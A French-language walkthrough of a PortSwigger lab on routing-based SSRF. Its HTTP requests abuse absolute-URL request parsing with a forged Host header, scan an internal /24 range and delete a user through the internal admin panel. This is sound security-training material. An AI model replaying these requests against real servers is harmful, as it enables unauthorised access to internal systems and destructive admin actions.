---
icon: globe
---

# SSRF via parsing incorrect de la requête

### SSRF via flawed request parsing

{% embed url="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing" %}

Ce laboratoire est vulnérable à une **SSRF basée sur le routage**. Le serveur interprète mal l’hôte réellement visé par la requête. L’objectif est d’atteindre le panneau d’administration interne, puis de supprimer l’utilisateur **carlos**.

### Observation initiale

Modifier directement l’en-tête `Host` ne fonctionne pas. La requête reste bloquée.

```http
Host: jord4n.pro
```

<figure><img src="../../.gitbook/assets/{7192E7EE-A757-4638-93B6-893D199E33D8}.png" alt=""><figcaption></figcaption></figure>

### Contournement du parsing

Le point clé est ici le format de la requête. Lorsque l’on utilise une **URL absolue**, l’application tente de résoudre l’hôte indiqué dans la ligne de requête. L’en-tête `Host` devient alors secondaire.

```html
GET https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/ HTTP/2
Host: test.com
```

La réponse confirme ce comportement. Le serveur essaie bien de joindre `test.com`.

```html
<h1>
    Server Error: Gateway Timeout (3) connecting to test.com
</h1>
```

<figure><img src="../../.gitbook/assets/{A17BCF4B-3432-416A-8F3D-00F5541A022F}.png" alt=""><figcaption></figcaption></figure>

### Recherche de l’hôte interne

On peut maintenant balayer la plage interne `192.168.0.0/24`. Le plus simple est d’utiliser **Intruder** sur le dernier octet.

```http
GET https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/ HTTP/2
Host: 192.168.0.X
```

L’adresse `192.168.0.92` répond avec un code `302`. Cette réponse indique la présence du panneau d’administration.

<figure><img src="../../.gitbook/assets/{63A701A1-3BC9-49C8-847A-F7B415248FF7}.png" alt=""><figcaption></figcaption></figure>

### Suppression de l’utilisateur

Après avoir identifié l’hôte interne, on ouvre `/admin`. On récupère ensuite le token CSRF de la page. Il suffit alors d’envoyer la requête de suppression vers l’hôte interne.

```http
POST https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/admin/delete HTTP/2
Host: 192.168.0.92

csrf=Rrh5bY7GRvuOjDW1nTUWrIjaqAdlTvtW&username=carlos
```

La suppression de **carlos** valide le laboratoire.

<figure><img src="../../.gitbook/assets/{0CC2D30A-8DF9-4A1C-B87C-A3D10581891C}.png" alt=""><figcaption></figcaption></figure>
